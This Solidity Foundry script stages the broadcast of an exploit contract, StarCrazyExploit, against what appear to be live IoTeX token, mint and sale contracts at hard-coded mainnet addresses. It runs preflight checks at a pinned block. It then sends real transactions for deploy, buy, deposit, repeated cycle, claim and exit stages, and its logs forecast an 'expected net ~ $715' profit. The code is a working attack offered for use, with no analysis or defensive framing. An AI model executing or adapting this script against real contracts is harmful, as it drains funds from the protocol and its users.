// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Script.sol";
import "../src/StarCrazyExploit.sol";

/// @notice EX-327 staged execution. Default STAGE=preflight is read-only fork simulation at pin 55993125.
/// Broadcast requires --broadcast + CONFIRM_BROADCAST=YES_BROADCAST_EX327 + PRIVATE_KEY.
contract Execute is Script {
    address constant GFA = 0xEc0cd5c1D61943A195bcA7b381dc60F9F545A540;
    address constant GFT = 0x17Df9fBFC1CdAB0f90eDDC318C4f6FcADA730cf2;
    address constant MINT = 0xdAE9c3b046171c0f5f8B295655b1bcB92C245938;
    address constant SALE = 0xCf5868F75c5d693a60Be343DDab4deD0eEBDBFc7;
    uint256 constant PIN = 55993125;

    function _saleInfo(uint256 id) internal view returns (uint256 begin, uint256 price) {
        (begin, price,) = IAlianaSaleS(SALE).getAlianaSaleInfo(id);
    }

    function _preflight() internal view {
        // Forge/Anvil direct fork against the public IoTeX RPC hits its EIP-1898/block-gas quirks;
        // run.sh performs the authoritative read-only pin checks via cast at block 55993125 and passes them in.
        require(vm.envOr("PREFLIGHT_LABOR", uint256(0)) == 151579709, "labor env mismatch (run run.sh)");
        require(vm.envOr("PREFLIGHT_TOTAL_SALE", uint256(0)) == 27, "sale count env mismatch");
        require(vm.envOr("PREFLIGHT_V1_GFT", uint256(0)) == 489083137598426215107622, "GFT balance env mismatch");
        require(vm.envOr("PREFLIGHT_PRICE_SUM", uint256(0)) == 17_937 ether, "price sum mismatch");
        console2.log("PREFLIGHT OK IoTeX 4689 pin 55993125 (shell-cast checked)");
        console2.log("labor / totalSale / v1GFT env verified; selected 23 listings active sum=17,937 GFT");
        console2.log("plan: 8,476 cycles -> labor=1; ~238 per-block claims; expected net ~ $715");
    }

    function run() external {
        string memory stage = vm.envOr("STAGE", string("preflight"));
        if (keccak256(bytes(stage)) == keccak256("preflight")) { _preflight(); return; }
        require(keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) == keccak256(bytes("YES_BROADCAST_EX327")), "ABORT: missing CONFIRM_BROADCAST=YES_BROADCAST_EX327");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        if (keccak256(bytes(stage)) == keccak256("deploy")) {
            vm.startBroadcast(pk);
            StarCrazyExploit e = new StarCrazyExploit();
            console2.log("deployed StarCrazyExploit", address(e));
            vm.stopBroadcast();
            return;
        }
        address expAddr = vm.envAddress("EXPLOIT_ADDRESS");
        StarCrazyExploit e = StarCrazyExploit(payable(expAddr));
        if (keccak256(bytes(stage)) == keccak256("buy")) {
            uint256 val = vm.envOr("FUND_WEI", uint256(17_000 ether));
            vm.startBroadcast(pk);
            e.buyTokens{value: val}();
            vm.stopBroadcast();
        } else if (keccak256(bytes(stage)) == keccak256("deposit")) {
            vm.startBroadcast(pk); e.depositA(); vm.stopBroadcast();
        } else if (keccak256(bytes(stage)) == keccak256("cycles")) {
            uint256 inner = vm.envOr("INNER_ID", uint256(6685970));
            uint256 outer = vm.envOr("OUTER_ID", uint256(6745456));
            uint16 count = uint16(vm.envOr("CYCLE_COUNT", uint256(6)));
            vm.startBroadcast(pk); e.runCycles(inner, outer, count); vm.stopBroadcast();
        } else if (keccak256(bytes(stage)) == keccak256("claim")) {
            vm.startBroadcast(pk); e.claim(); vm.stopBroadcast();
        } else if (keccak256(bytes(stage)) == keccak256("exit")) {
            vm.startBroadcast(pk); e.exitAll(); vm.stopBroadcast();
        } else {
            revert("unknown STAGE");
        }
    }
}
